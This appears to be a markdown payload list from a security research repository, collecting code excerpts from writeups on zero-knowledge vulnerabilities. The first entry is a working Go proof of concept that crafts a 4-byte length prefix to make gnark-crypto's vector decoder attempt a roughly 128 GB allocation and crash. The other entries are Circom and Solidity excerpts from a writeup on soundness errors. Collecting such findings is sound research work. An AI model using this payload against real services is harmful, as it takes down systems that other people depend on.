# Payloads — zk

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. 🛡️ Critical DoS Vulnerability in Ethereum ZK Library gnark-crypto
- Source: `telegram writeups (verbatim excerpts)`

```
package main
import (
    "bytes"
    "encoding/binary"
    "fmt"
    "log"
    "github.com/consensys/gnark-crypto/ecc/bn254/fr"
)
func main() {
    // Craft malicious payload: just 4 bytes claiming 4 billion elements
    maliciousLength := uint32(0xFFFFFFFF)
    
    buf := new(bytes.Buffer)
    if err := binary.Write(buf, binary.BigEndian, maliciousLength); err != nil {
        log.Fatal(err)
    }
    
    // This will attempt to allocate ~128 GB and crash
    var vec fr.Vector
    _, err := vec.ReadFrom(buf)
    if err != nil {
        fmt.Printf("Error: %v\n", err)
    }
}
```

## 2. 🔐 Soundness Errors in ZK Schemes and Their Risks
- Source: `telegram writeups (verbatim excerpts)`

```
pragma circom 2.1.6;
include "circomlib/comparators.circom";
template WithdrawFixed(n) {
(...)
  computedNew <== oldBal - amount;
  // FIX: bind the public output the verifier/contract uses
  newBal === computedNew;
}
```

## 3. 🔐 Soundness Errors in ZK Schemes and Their Risks
- Source: `telegram writeups (verbatim excerpts)`

```
function withdraw(address _l1Receiver) external payable override {
  uint256 amount = _burnMsgValue();
bytes memory message = _getL1WithdrawMessage(_l1Receiver, amount);
  L1_MESSENGER_CONTRACT.sendToL1(message);
  emit Withdrawal(msg.sender, _l1Receiver, amount);
}
function _getL1WithdrawMessage(address _to, uint256 _amount) internal pure returns (bytes memory) {
  return abi.encodePacked(IMailbox.finalizeEthWithdrawal.selector, _to, _amount);
}
```
